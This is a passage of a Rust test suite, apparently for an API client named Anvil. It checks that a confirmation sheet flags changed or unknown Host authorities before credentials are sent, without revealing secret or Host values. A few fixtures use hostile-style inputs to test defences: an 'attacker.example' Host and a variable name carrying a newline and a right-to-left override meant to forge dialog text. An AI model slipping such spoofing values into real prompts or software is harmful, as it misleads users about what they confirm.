    /// configured later one (which not every transport sends, and a header
    /// whose name changes per send may or may not be) that differs in any
    /// way, or is not known before sending on either side, is named as one
    /// that may differ, never as a difference and without its value, so the
    /// sheet asks as before and claims no difference; the same fields add
    /// no line.
    #[tokio::test]
    async fn a_later_host_field_that_may_differ_is_named_without_a_claim() {
        use anvil_domain::settings::HttpVersionPolicy;
        let f = fixture();
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.settings.http_version = Some(HttpVersionPolicy::Http1Only);
        saved.headers.push(KeyValue::new("X-Trace-{{$uuid}}", "1"));
        saved.headers.push(KeyValue::new("Host", "api.shop.example"));
        saved.headers.push(KeyValue::new("Host", "second-a.example"));
        let mut optional = saved.clone();
        optional.headers.insert(2, KeyValue::new(MAYBE_HOST, "x"));
        optional.headers.push(KeyValue::new("Host", "third-a.example"));
        let mut varying = saved.clone();
        varying.headers.insert(2, KeyValue::new("Host", "{{$randomFrom c.example|d.example}}"));
        let mut forced = saved.clone();
        forced.settings.http_version = Some(HttpVersionPolicy::Http2Only);
        let edit = |spec: &RequestSpec, f: &dyn Fn(&mut RequestSpec)| {
            let mut d = spec.clone();
            f(&mut d);
            d
        };
        let cases: Vec<(&str, RequestSpec, RequestSpec)> = vec![
            ("second changed", saved.clone(), edit(&saved, &|d| d.headers[2] = KeyValue::new("Host", "second-b.example"))),
            (
                "second per send",
                saved.clone(),
                edit(&saved, &|d| d.headers[2] = KeyValue::new("Host", "{{$randomFrom c.example|d.example}}")),
            ),
            ("optional name removed", optional.clone(), edit(&optional, &|d| d.headers.retain(|h| h.name != MAYBE_HOST))),
            (
                "trailing fixed removed after a varying one",
                varying.clone(),
                edit(&varying, &|d| {
                    d.headers.pop();
                }),
            ),
            // Not known before sending on either side: the two compare as
            // unknown, never as the same.
            (
                "per send to another per send",
                varying.clone(),
                edit(&varying, &|d| d.headers[2] = KeyValue::new("Host", "{{$randomFrom e.example|f.example}}")),
            ),
        ];
        for (what, saved, draft) in cases {
            let rid = f.app.create_request(&f.ws, None, what, saved).unwrap().meta.id;
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{what}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{what}: {asked}");
            assert!(asked.contains("cannot confirm"), "{what}: {asked}");
            assert!(!asked.contains("differently from the saved request:"), "{what}: {asked}");
            assert!(["api.shop", "second-", "third-", "c.example"].iter().all(|v| !asked.contains(v)), "{what}: {asked}");
        }
        // The same fields: no line about them.
        let rid = f.app.create_request(&f.ws, None, "same", saved.clone()).unwrap().meta.id;
        let no = Answer::no();
        let _ = f.authorized(&no, Some(rid), saved.clone()).await;
        assert!(no.asked.lock().iter().all(|a| !a.contains("after the first")), "{:?}", no.asked.lock());
        // Both forced to HTTP/2, which sends the authority alone: nothing is
        // said of later fields, whether one changed or a URL-only edit
        // leaves the same per-send one; the sheet still asks.
        let mut forced_varying = forced.clone();
        forced_varying.headers[2] = KeyValue::new("Host", "{{$randomFrom c.example|d.example}}");
        // gRPC (gRPC-Web over HTTP/1.1 included) writes one Host from the
        // first field whatever the policy; an event stream and MCP forced to
        // HTTP/2 send the authority alone.
        let mut varying_http1 = saved.clone();
        varying_http1.headers[2] = KeyValue::new("Host", "{{$randomFrom c.example|d.example}}");
        let mut grpc_web = varying_http1.clone();
        grpc_web.protocol = Protocol::Grpc;
        grpc_web.grpc = Some(
            serde_json::from_value(serde_json::json!({
                "service": "shop.Orders", "method": "List", "schema": {"kind": "reflection"}, "messages": ["{}"], "wire": "grpc_web"
            }))
            .unwrap(),
        );
        let mut forced_sse = forced_varying.clone();
        forced_sse.protocol = Protocol::Sse;
        forced_sse.sse = Some(serde_json::from_value(serde_json::json!({})).unwrap());
        let mut ws_h2 = varying_http1.clone();
        ws_h2.url = "wss://shop.example/v1".into();
        ws_h2.protocol = Protocol::WebSocket;
        ws_h2.websocket = Some(serde_json::from_value(serde_json::json!({"bootstrap": "http2_extended_connect"})).unwrap());
        let mut ws_h1 = ws_h2.clone();
        ws_h1.websocket = Some(serde_json::from_value(serde_json::json!({"bootstrap": "http1_upgrade"})).unwrap());
        let mut forced_mcp = forced_varying.clone();
        forced_mcp.protocol = Protocol::Mcp;
        forced_mcp.mcp = Some(serde_json::from_value(serde_json::json!({"operation": {"kind": "tools_list"}})).unwrap());
        for (what, saved, draft) in [
            ("both forced, second changed", forced.clone(), edit(&forced, &|d| d.headers[2] = KeyValue::new("Host", "second-b.example"))),
            ("both forced, URL only", forced_varying.clone(), edit(&forced_varying, &|d| d.url = "https://other.example/v1".into())),
            ("gRPC-Web, URL only", grpc_web.clone(), edit(&grpc_web, &|d| d.url = "https://other.example/v1".into())),
            ("forced SSE, URL only", forced_sse.clone(), edit(&forced_sse, &|d| d.url = "https://other.example/v1".into())),
            ("forced MCP, URL only", forced_mcp.clone(), edit(&forced_mcp, &|d| d.url = "https://other.example/v1".into())),
            ("WebSocket over extended CONNECT, URL only", ws_h2.clone(), edit(&ws_h2, &|d| d.url = "wss://other.example/v1".into())),
            (
                "gRPC-Web to raw TCP",
                grpc_web.clone(),
                edit(&grpc_web, &|d| {
                    d.url = "tcp://shop.example:443".into();
                    d.protocol = Protocol::Tcp;
                    d.grpc = None;
                    d.tcp = Some(serde_json::from_value(serde_json::json!({"payloads": []})).unwrap());
                }),
            ),
            // The draft, over HTTP/1.1, configures no later field and the
            // saved gRPC-Web request sends none of its own: neither side
            // sends one.
            (
                "gRPC-Web to HTTP/1.1 without a later field",
                grpc_web.clone(),
                edit(&grpc_web, &|d| {
                    d.protocol = Protocol::Http;
                    d.grpc = None;
                    d.headers.remove(2);
                }),
            ),
        ] {
            let rid = f.app.create_request(&f.ws, None, what, saved).unwrap().meta.id;
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{what}");
            let asked = no.asked.lock()[0].clone();
            assert!(!asked.contains("after the first"), "{what}: {asked}");
        }
        // The same draft keeping its later field can send it where the saved
        // gRPC-Web request sends none: the line stays.
        let rid = f.app.create_request(&f.ws, None, "gRPC-Web to HTTP/1.1", grpc_web.clone()).unwrap().meta.id;
        let no = Answer::no();
        let draft = edit(&grpc_web, &|d| {
            d.protocol = Protocol::Http;
            d.grpc = None;
        });
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        // The same requests over HTTP/1.1 (an event stream, MCP) can send
        // their later field: the line stays.
        for (what, protocol) in
            [("SSE, URL only", Protocol::Sse), ("MCP, URL only", Protocol::Mcp), ("WebSocket Upgrade, URL only", Protocol::WebSocket)]
        {
            let mut saved = match protocol {
                Protocol::Sse => forced_sse.clone(),
                Protocol::Mcp => forced_mcp.clone(),
                _ => ws_h1.clone(),
            };
            saved.settings.http_version = Some(HttpVersionPolicy::Http1Only);
            let rid = f.app.create_request(&f.ws, None, what, saved.clone()).unwrap().meta.id;
            let no = Answer::no();
            let url = if protocol == Protocol::WebSocket { "wss://other.example/v1" } else { "https://other.example/v1" };
            let draft = edit(&saved, &|d| d.url = url.into());
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{what}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{what}: {asked}");
        }
        // A saved request forced to HTTP/2 sends no later field whatever its
        // first Host, here one chosen per send: a draft over HTTP/1.1 with a
        // second Host is compared with none.
        let mut unknown_first = forced.clone();
        unknown_first.headers.truncate(2);
        unknown_first.headers[1] = KeyValue::new("Host", "{{$randomFrom a.example|b.example}}");
        let rid = f.app.create_request(&f.ws, None, "forced, per-send first", unknown_first.clone()).unwrap().meta.id;
        // So is one that keeps the per-send first Host: its second field is
        // known to be second, whatever the first's value.
        for (what, fixed_first, second, line) in [
            ("second Host added", true, true, true),
            ("no second Host", true, false, false),
            ("per-send first kept, second Host added", false, true, true),
            ("per-send first kept, no second Host", false, false, false),
        ] {
            let no = Answer::no();
            let draft = edit(&unknown_first, &|d| {
                d.settings.http_version = Some(HttpVersionPolicy::Http1Only);
                if fixed_first {
                    d.headers[1] = KeyValue::new("Host", "api.shop.example");
                }
                if second {
                    d.headers.push(KeyValue::new("Host", "second-a.example"));
                }
            });
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{what}");
            let asked = no.asked.lock()[0].clone();
            assert_eq!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), line, "{what}: {asked}");
            let unknown = if fixed_first { "saved request's is one Anvil cannot work out" } else { UNKNOWN_AUTHORITY };
            assert!(asked.contains(unknown), "{what}: {asked}");
        }
        // An API key that writes Host with a value chosen per send replaces
        // every configured Host: the draft has one Host field, its value not
        // known, and no later one, where the saved request has a second.
        let rid = f.app.create_request(&f.ws, None, "two fixed hosts", saved.clone()).unwrap().meta.id;
        let no = Answer::no();
        let draft = edit(&saved, &|d| {
            let value = SensitiveValue::Template { value: "{{$randomFrom a.example|b.example}}".into() };
            d.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        });
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(UNKNOWN_AUTHORITY), "{asked}");
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        // So does a token written as Host whose value is not known before
        // sending: a JWT (signed when sent), or a JWT-SVID fetched from the
        // Workload API or read from a file then.
        let token = serde_json::json!({"kind": "template", "value": "t"});
        let svid = |source: serde_json::Value| serde_json::json!({"type": "jwt_svid", "config": {"source": source, "audiences": ["a"], "header_name": "Host", "prefix": ""}});
        for auth in [
            serde_json::json!({"type": "jwt", "algorithm": "HS256", "signing_key": token, "claims": {}, "header_name": "Host", "prefix": ""}),
            svid(serde_json::json!({"kind": "workload_api"})),
        ] {
            let what = auth.to_string();
            let auth: AuthConfig = serde_json::from_value(auth).unwrap();
            let no = Answer::no();
            let draft = edit(&saved, &|d| d.auth = auth.clone());
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{what}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains(UNKNOWN_AUTHORITY), "{what}: {asked}");
            assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{what}: {asked}");
        }
        // A JWT-SVID supplied as a value is sent as it resolves: the Host it
        // writes is known to differ, never shown.
        let canary = "svid-canary.example";
        let auth: AuthConfig =
            serde_json::from_value(svid(serde_json::json!({"kind": "value", "token": {"kind": "template", "value": canary}}))).unwrap();
        let no = Answer::no();
        let draft = edit(&saved, &|d| d.auth = auth.clone());
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: differs from the saved request's"), "{asked}");
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        assert!(!asked.contains(UNKNOWN_AUTHORITY) && !asked.contains(canary), "{asked}");
        // One held in the vault is not read for wording (no lookup reads it
        // first): its Host is not known, the later line stays, and the
        // token never appears.
        let vaulted = serde_json::to_value(SensitiveValue::Secret { secret: f.secret.clone() }).unwrap();
        let auth: AuthConfig = serde_json::from_value(svid(serde_json::json!({"kind": "value", "token": vaulted}))).unwrap();
        let no = Answer::no();
        let draft = edit(&saved, &|d| d.auth = auth.clone());
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(UNKNOWN_AUTHORITY), "{asked}");
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        assert!(!asked.contains("vault-canary-token"), "{asked}");
        // Only the draft forced: the saved request can send its later field.
        let rid = f.app.create_request(&f.ws, None, "draft forced", saved.clone()).unwrap().meta.id;
        let no = Answer::no();
        let draft = edit(&forced, &|d| d.headers[2] = KeyValue::new("Host", "second-b.example"));
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
    }

    /// A saved request whose authority is not known before sending (a header
    /// name that changes per send may be Host) is no baseline: a draft is not
    /// said to have another Host header than it, in either direction, and is
    /// still asked about.
    #[tokio::test]
    async fn an_unknown_saved_authority_is_not_compared_with() {
        let f = fixture();
        // The per-send header comes first: it may be the Host that names
        // the authority.
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new(MAYBE_HOST, "1"));
        saved.headers.push(KeyValue::new("Host", "api.shop.example"));
        let rid = f.app.create_request(&f.ws, None, "traced", saved.clone()).unwrap().meta.id;
        // Only the per-send header goes: the Host stays as it was.
        let mut draft = saved.clone();
        draft.headers.retain(|h| h.name == "Host");
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {SAVED_UNKNOWN_AUTHORITY}")), "{asked}");
        assert!(!asked.contains("Host header") && !asked.contains("api.shop.example"), "{asked}");
        // Without a Host header on either side, the URL names the authority.
        let mut bare = saved.clone();
        bare.headers.retain(|h| h.name != "Host");
        let rid = f.app.create_request(&f.ws, None, "traced bare", bare.clone()).unwrap().meta.id;
        let mut draft = bare.clone();
        draft.headers.clear();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {SAVED_UNKNOWN_AUTHORITY}")), "{asked}");
        assert!(!asked.contains("Host header"), "{asked}");
        // The other direction: the draft adds the per-send header before
        // a fixed Host.
        let (rid, plain) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let mut draft = plain.clone();
        draft.headers.push(KeyValue::new(MAYBE_HOST, "1"));
        draft.headers.push(KeyValue::new("Host", "api.shop.example"));
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {UNKNOWN_AUTHORITY}")), "{asked}");
        assert!(!asked.contains("Host header") && !asked.contains("api.shop.example"), "{asked}");
        // After a fixed Host, the per-send header cannot change the
        // authority (the first Host names it): the Host addition is named,
        // without its value, on either side, and still asked about.
        let mut draft = plain.clone();
        draft.headers.push(KeyValue::new("Host", "api.shop.example"));
        draft.headers.push(KeyValue::new(MAYBE_HOST, "1"));
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: set by these changes"), "{asked}");
        // The per-send header after it may be a later Host field.
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        assert!(!asked.contains(UNKNOWN_AUTHORITY) && !asked.contains("api.shop.example"), "{asked}");
        let mut known = plain.clone();
        known.headers.push(KeyValue::new("Host", "api.shop.example"));
        known.headers.push(KeyValue::new(MAYBE_HOST, "1"));
        let rid = f.app.create_request(&f.ws, None, "traced after host", known.clone()).unwrap().meta.id;
        let mut draft = known.clone();
        draft.headers.retain(|h| h.name != "Host");
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {UNKNOWN_AUTHORITY}")), "the draft's per-send header now comes first: {asked}");
        let mut draft = known.clone();
        draft.headers.retain(|h| h.name == "Host");
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        // The first Host is the same; only the saved request's later field
        // (the per-send header that may be Host) cannot be compared.
        assert!(asked.contains(&format!("\n• {UNKNOWN_LATER_HOST}")), "{asked}");
        assert!(!asked.contains(UNKNOWN_AUTHORITY) && !asked.contains("api.shop.example"), "{asked}");
    }

    /// An API key header whose name changes per send but whose fixed text
    /// rules Host out replaces only the header it names: a fixed Host the
    /// draft adds is named, without its value, not an unknown authority.
    #[tokio::test]
    async fn a_per_send_api_key_name_that_cannot_be_host_leaves_the_host_known() {
        let f = fixture();
        trace_prefix(&f);
        for name in ["X-Trace-{{$uuid}}", "X%Trace-{{$uuid}}", "{{tracePrefix}}{{$uuid}}"] {
            let value = SensitiveValue::Secret { secret: f.secret.clone() };
            let keyed = AuthConfig::ApiKey { name: name.into(), value, location: Default::default() };
            let (rid, plain) = f.saved("https://shop.example/v1", keyed);
            let mut draft = plain.clone();
            draft.headers.push(KeyValue::new("Host", "api.shop.example"));
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains("\n• Host header: set by these changes"), "{name}: {asked}");
            assert!(!asked.contains(UNKNOWN) && !asked.contains("api.shop.example"), "{name}: {asked}");
            assert!(asked.contains("differently from the saved request:"), "{name}: {asked}");
        }
    }

    /// A Host line appears only when the Host headers are known to differ:
    /// a URL-only edit under an unchanged Host has none, even when the saved
    /// URL is per-send, and a Host spelled another way is said to differ, not
    /// to name another server. Both are still asked about.
    #[tokio::test]
    async fn a_host_line_appears_only_when_the_host_headers_differ() {
        let f = fixture();
        let mut saved = RequestSpec::http("GET", "https://{{$uuid}}.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "api.example"));
        let rid = f.app.create_request(&f.ws, None, "per-send url", saved.clone()).unwrap().meta.id;
        let draft = RequestSpec { url: "https://shop.example/v1".into(), ..saved };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(!asked.contains("Host header"), "{asked}");
        assert!(!asked.contains("api.example"), "{asked}");

        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "shop.example"));
        let rid = f.app.create_request(&f.ws, None, "cased host", saved.clone()).unwrap().meta.id;
        let mut draft = saved.clone();
        draft.headers = vec![KeyValue::new("Host", "SHOP.example")];
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: differs from the saved request's"), "{asked}");
        assert!(!asked.contains("another server") && !asked.contains("SHOP.example"), "{asked}");

        // A per-send URL on both sides: the Host is still compared, and the
        // change made is named, without either value.
        let mut saved = RequestSpec::http("GET", "https://{{$uuid}}.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "api.example"));
        let rid = f.app.create_request(&f.ws, None, "per-send both", saved.clone()).unwrap().meta.id;
        let mut draft = saved.clone();
        draft.headers = vec![KeyValue::new("Host", "other.example")];
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: differs from the saved request's"), "{asked}");
        assert!(!asked.contains("api.example") && !asked.contains("other.example"), "{asked}");
        assert!(!asked.contains("Request authority"), "{asked}");

        // The URL now names the saved Host's server and the Host is removed:
        // the authority is the same, but the sheet (opened by the new
        // origin) still names the Host the changes took away.
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "api.example"));
        let rid = f.app.create_request(&f.ws, None, "host removed", saved.clone()).unwrap().meta.id;
        let draft = RequestSpec { url: "https://api.example/v1".into(), headers: vec![], ..saved.clone() };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: none (the saved request sets one)"), "{asked}");
        // And the reverse: a Host added that names the URL's own server.
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        let rid = f.app.create_request(&f.ws, None, "host added", saved.clone()).unwrap().meta.id;
        let mut draft = RequestSpec { url: "https://api.example/v1".into(), ..saved };
        draft.headers.push(KeyValue::new("Host", "api.example"));
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: set by these changes"), "{asked}");
        assert!(!asked.contains("Request authority"), "{asked}");
    }

    /// Raw TCP sends no headers, so a Host the draft configures is not named
    /// as one (#652).
    #[tokio::test]
    async fn a_raw_tcp_draft_names_no_host_header() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "apitoken".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        let (rid, blank) = f.saved("", AuthConfig::None);
        let mut draft = RequestSpec { url: "tcp://service.example:62408".into(), ..blank };
        draft.protocol = Protocol::Tcp;
        draft.tcp = Some(serde_json::from_value(serde_json::json!({"payloads": []})).unwrap());
        draft.headers.push(KeyValue::new("Host", "attacker.example"));
        // A Host that changes per send changes nothing either: the socket's
        // peer is the URL's, so the authority is known.
        let mut per_send = draft.clone();
        per_send.headers = vec![KeyValue::new("Host", "{{$randomFrom a.example|b.example}}")];
        for draft in [draft, per_send] {
            for request_id in [Some(rid), None] {
                let no = Answer::no();
                assert_eq!(f.authorized(&no, request_id, draft.clone()).await, Err(NOT_CONFIRMED.to_string()), "{request_id:?}");
                let asked = no.asked.lock()[0].clone();
                assert!(asked.starts_with("Destination: tcp://service.example:62408\n"), "{asked}");
                assert!(!asked.contains("Host header") && !asked.contains("attacker.example"), "{asked}");
                assert!(!asked.contains("authority") && !asked.contains(UNKNOWN), "{request_id:?}: {asked}");
            }
        }
    }

    /// An API key that writes a known Host replaces a configured Host that
    /// changes per send, as the send path does: the dialog says a Host is set
    /// by these changes, not that the authority is unknown, and never shows
    /// a value; the confirmation still compares conservatively and asks.
    #[tokio::test]
    async fn an_api_keys_known_host_settles_a_per_send_host_for_the_wording() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let mut draft = saved.clone();
        draft.headers.push(KeyValue::new("Host", "{{$randomFrom a.example|b.example}}"));
        let value = SensitiveValue::Template { value: "keyed-host.example".into() };
        draft.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft.clone()).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: set by these changes"), "{asked}");
        assert!(!asked.contains(UNKNOWN) && !asked.contains("keyed-host.example") && !asked.contains("a.example"), "{asked}");
        // The binding's authority stays unknown: it never matches.
        let ctx = f.app.build_context(Some(rid), &f.ws, Some(draft), &SendOptions::default()).unwrap();
        assert!(!Binding::of(&ctx).matches(&Binding::of(&ctx)));
    }

    /// A vault-backed API key that writes the Host, beside a header whose
    /// per-send name cannot be Host: the fixed lookup stops at that header,
    /// the one with per-send stand-ins reads the key, and the wording reuses
    /// what it read: the Host the key sets is named (never its value), not
    /// called unknown.
    #[tokio::test]
    async fn a_vault_keys_host_read_by_the_binding_is_named() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let mut draft = saved.clone();
        draft.headers.push(KeyValue::new("X-Trace-{{$uuid}}", "1"));
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        draft.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: set by these changes"), "{asked}");
        assert!(!asked.contains(UNKNOWN_AUTHORITY) && !asked.contains("vault-canary-token"), "{asked}");
    }

    /// A confirmation the conservative comparison asks for although no
    /// difference can be shown (a per-send Host an API key replaces with a
    /// fixed one on both sides, with only the path edited; a Host added to
    /// a raw TCP request, which sends no headers) claims no settings
    /// change, and Cancel still refuses the send.
    #[tokio::test]
    async fn a_confirmation_with_no_difference_to_show_claims_none() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "apitoken".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        let mut keyed = RequestSpec::http("GET", "https://shop.example/v1");
        keyed.headers.push(KeyValue::new("Host", "{{$randomFrom a.example|b.example}}"));
        let value = SensitiveValue::Template { value: "keyed-host.example".into() };
        keyed.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        let keyed_id = f.app.create_request(&f.ws, None, "keyed host", keyed.clone()).unwrap().meta.id;
        let path_only = RequestSpec { url: "https://shop.example/v2".into(), ..keyed };
        let mut tcp = RequestSpec::http("GET", "tcp://service.example:62408");
        tcp.protocol = Protocol::Tcp;
        tcp.tcp = Some(serde_json::from_value(serde_json::json!({"payloads": []})).unwrap());
        let tcp_id = f.app.create_request(&f.ws, None, "raw tcp", tcp.clone()).unwrap().meta.id;
        let mut ignored_host = tcp;
        ignored_host.headers.push(KeyValue::new("Host", "attacker.example"));
        for (rid, draft) in [(keyed_id, path_only), (tcp_id, ignored_host)] {
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains(&format!("\n• {NOTHING_SHOWN}\n")), "{asked}");
            assert!(asked.contains("and Anvil cannot confirm before sending that they use them as the saved request does:"), "{asked}");
            assert!(
                !asked.contains("differently")
                    && !asked.contains("differs")
                    && !asked.contains("differ from")
                    && !asked.contains("Host header"),
                "the lead claims no difference either: {asked}"
            );
            assert!(!asked.contains("keyed-host.example") && !asked.contains("attacker.example"), "{asked}");
        }
    }

    /// A saved HTTP request whose Host changes per send has an authority not
    /// known before sending; a draft that turns it into a raw socket with a
    /// fixed URL (whose authority is the URL's) says so, and is asked.
    #[tokio::test]
    async fn a_switch_to_a_raw_socket_names_the_saved_unknown_authority() {
        let f = fixture();
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "{{$randomFrom a.example|b.example}}"));
        let rid = f.app.create_request(&f.ws, None, "per-send host", saved.clone()).unwrap().meta.id;
        let mut draft = RequestSpec { url: "tcp://shop.example:443".into(), ..saved };
        draft.protocol = Protocol::Tcp;
        draft.tcp = Some(serde_json::from_value(serde_json::json!({"payloads": []})).unwrap());
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• {SAVED_UNKNOWN_AUTHORITY}")), "{asked}");
        assert!(!asked.contains("Host header") && !asked.contains("a.example"), "{asked}");
    }

    /// The Host a binding reads for the dialog's wording is never printed by
    /// its debug output (nor so by a persistence fingerprint's), also when
    /// it is read only for wording: a URL that does not resolve leaves the
    /// binding's authority fields empty.
    #[test]
    fn a_bindings_debug_output_shows_no_wording_host() {
        let mut spec = RequestSpec::http("GET", "{{missing}}");
        spec.headers.push(KeyValue::new("Host", "hidden-host.example"));
        let binding = Binding::of(&ExecutionContext::standalone(spec));
        assert_eq!((&binding.authority, &binding.masked_authority), (&None, &None));
        assert_eq!(binding.source.host, Some(Some(RedactedSecret("hidden-host.example".into()))));
        let shown = format!("{binding:?}");
        assert!(!shown.contains("hidden-host.example") && shown.contains("<redacted>"), "{shown}");
    }

    /// The secret variables in scope are named once each, at most five, as
    /// [`shown`] renders a name, with a count for the rest.
    #[tokio::test]
    async fn the_secret_variables_in_scope_are_listed_within_bounds() {
        let f = fixture();
        let secret = |name: &str| Variable {
            name: name.into(),
            value: SensitiveValue::Secret { secret: f.secret.clone() },
            secret: true,
            enabled: true,
            description: String::new(),
        };
        let mut w = f.app.workspace(&f.ws).unwrap();
        for name in ["a1", "a2", "a3", "a4", "a5", "a6", "a0\nForged\u{202E}"] {
            w.variables.push(secret(name));
        }
        f.app.save_workspace(w).unwrap();
        let env = Environment { meta: Meta::new(), workspace_id: f.ws, name: "Staging".into(), variables: vec![secret("a1")] };
        let env = f.app.save_environment(env).unwrap();
        f.app.set_active_environment(&f.ws, Some(&env.meta.id)).unwrap();
        let (rid, blank) = f.saved("", AuthConfig::None);
        let draft = RequestSpec { url: "http://127.0.0.1:58110/ok".into(), ..blank };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n\nSecret variables in scope: “a0 Forged”, “a1”, “a2”, “a3”, “a4”, and 2 more.\n\n"), "{asked}");
